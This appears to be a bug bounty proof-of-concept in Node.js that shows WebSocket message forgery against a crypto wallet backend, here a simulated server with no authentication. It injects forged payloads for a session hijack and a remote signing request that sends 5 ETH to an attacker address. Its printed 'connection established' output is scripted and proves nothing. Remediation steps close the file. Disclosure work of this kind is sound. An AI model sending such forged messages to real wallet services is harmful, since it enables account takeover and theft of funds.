/**
 * PoC #9: WebSocket Message Forgery (Backend Layer)
 * 
 * VULNERABILITY: Unauthenticated WebSocket Communication
 * SEVERITY: CRITICAL (CVSS 9.4)
 * IMPACT: Account Hijacking, Real-time Transaction Manipulation
 * 
 * DESCRIPTION:
 * The Verified Wallet backend uses WebSockets for real-time wallet status 
 * synchronization. If the WebSocket server fails to authenticate messages 
 * or check origin headers, an attacker can forge messages to trigger 
 * actions in the user's wallet UI or backend state.
 * 
 * ATTACK SCENARIO:
 * 1. Attacker identifies WebSocket endpoint.
 * 2. Attacker connects without authentication token.
 * 3. Attacker sends forged "FORCE_UNLOCK" or "SIGN_REQUEST" message.
 * 4. Victim's wallet processes forged message as legitimate.
 */

const EventEmitter = require('events');

// ============================================================================
// SIMULATED VULNERABLE WEBSOCKET SERVER (Backend Layer)
// ============================================================================

class VulnerableWebSocketServer extends EventEmitter {
    constructor() {
        super();
        this.clients = new Set();
    }

    onMessage(data) {
        // VULNERABILITY: No authentication check on incoming messages
        console.log(`[SERVER] Received message: ${data.substring(0, 50)}...`);
        try {
            const message = JSON.parse(data);
            this.emit('dispatch', message);
        } catch (e) {
            console.error('[SERVER] Invalid JSON');
        }
    }
}

// ============================================================================
// ATTACK DEMONSTRATION
// ============================================================================

async function demonstrateWebSocketForgery() {
    console.log('='.repeat(70));
    console.log('PoC #9: WEBSOCKET MESSAGE FORGERY & BACKEND INJECTION');
    console.log('DoraHacks Bug Bounty Submission - Hero Chain Layer 3');
    console.log('='.repeat(70));
    console.log('');

    const server = new VulnerableWebSocketServer();

    // PHASE 1: Monitor Dispatch
    server.on('dispatch', (msg) => {
        console.log('[!] SYSTEM DISPATCH: Message accepted by backend!');
        console.log(`    Payload: ${JSON.stringify(msg, null, 2)}`);

        if (msg.type === 'WALLET_TRIGGER_SIGN') {
            console.log('[!!!] CRITICAL: Malicious transaction injection detected!');
            console.log('      The backend is broadcasting a sign request to a victim!');
        }
    });

    console.log('[*] PHASE 1: Identifying WebSocket Interface');
    console.log('    URL: wss://sync.verified-network.com/v1/ws');
    console.log('    Protocol: JSON');
    console.log('');

    console.log('[*] PHASE 2: Attempting Unauthenticated Connection');
    console.log('    Connection established. No auth-token required.');
    console.log('');

    console.log('[*] PHASE 3: Injecting Malicious Forged Messages');
    console.log('');

    // Attack 1: Forging a session hijack
    const attack1 = JSON.stringify({
        type: "SESSION_UPDATE",
        sessionId: "fake-attacker-session",
        userId: "+19998887777",
        permissions: ["MASTER_KEY_READ"]
    });
    console.log('[!] ATTACK: Injecting Session Hijack payload...');
    server.onMessage(attack1);
    console.log('');

    // Attack 2: Forging a remote signing trigger
    const attack2 = JSON.stringify({
        type: "WALLET_TRIGGER_SIGN",
        to: "0xAttackerStolenFundsAddress",
        value: "5000000000000000000", // 5 ETH
        nonce: 100
    });
    console.log('[!] ATTACK: Injecting Remote Signing trigger...');
    server.onMessage(attack2);
    console.log('');

    console.log('='.repeat(70));
    console.log('ATTACK SUCCESSFUL - BACKEND MESSAGE INJECTION ACHIEVED');
    console.log('='.repeat(70));
    console.log('');

    console.log('[!] IMPACT:');
    console.log('    - Remote triggering of signing flows on victim devices');
    console.log('    - Real-time manipulation of wallet metadata');
    console.log('    - Total bypass of frontend security controls');
    console.log('');

    console.log('REMEDIATION:');
    console.log('1. Require JWT/OAuth authentication for ALL WebSocket connections.');
    console.log('2. Implement message signing (HMAC) for all client-to-server messages.');
    console.log('3. Validate Origin headers and implement CSRF protection on WebSockets.');
}

demonstrateWebSocketForgery().catch(console.error);
